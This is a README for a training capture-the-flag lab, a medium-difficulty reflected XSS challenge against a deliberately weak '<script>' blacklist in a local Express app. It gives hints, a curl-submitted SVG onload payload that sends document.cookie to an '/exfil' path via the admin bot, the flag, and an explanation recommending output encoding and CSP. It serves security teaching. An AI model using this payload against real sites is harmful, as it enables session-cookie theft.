# Reflected XSS — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — a naive blacklist filter is now in place

## Objective

ReflectWave's security team "fixed" the easy-tier bug by stripping the
literal substring `<script>` (and `</script>`) from the query. Get past it.

Flag: `FLAG{reflected_xss_medium_ok}`

## How to Run

```bash
chmod +x run.sh
PORT=11002 ./run.sh   # defaults to 11002 already
```

Visit: `http://localhost:11002`

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — iterate on bypass payloads against
  `/search` quickly
- **curl** — to submit the working payload for review and poll the solve

## Hints

1. Confirm your easy-tier `<script>` payload is now stripped — check the
   page source, not just the rendered output.
2. The filter only knows about one tag. HTML can execute JavaScript
   through dozens of other elements and attributes — anything with an
   `on*` event handler attribute.
3. Some of those events need user interaction or a failed resource load
   to fire. Others fire automatically the moment the element is parsed.
   You want the latter.
4. An SVG element has a `load` event, just like images and the window
   itself — and `<svg>` isn't blocked by this filter at all.

## Curl Hints

```bash
# Confirm the filter strips this now:
curl -s "http://localhost:11002/search?q=<script>fetch(1)</script>"

# Bypass — SVG has an onload event too, and isn't filtered:
PAYLOAD='http://localhost:11002/search?q=<svg onload=fetch("/exfil?stolen="%2Bdocument.cookie)>'

curl -s -X POST http://localhost:11002/report-to-admin \
  --data-urlencode "url=$PAYLOAD"

sleep 2
curl -s http://localhost:11002/check-solve
```

## What's Actually Happening (read after solving)

```js
function weakFilter(input) {
  return input.replace(/<script>/g, '').replace(/<\/script>/g, '');
}
```

This blocks one specific tag and nothing else. JavaScript execution in
HTML doesn't require `<script>` at all — any element with an `on*`
event-handler attribute runs arbitrary JS when that event fires, and
several events (`onload` on `<svg>`/`<body>`/`<img>`, `ontoggle` on an
initially-`open` `<details>`, and others) fire automatically with zero
user interaction. Blacklisting specific tags or strings is why this bug
class survives real-world "fixes" so often — the real solution is
context-aware output encoding (escape for the HTML context you're
writing into) combined with a strict Content-Security-Policy as
defense-in-depth, not pattern-matching known-bad substrings.
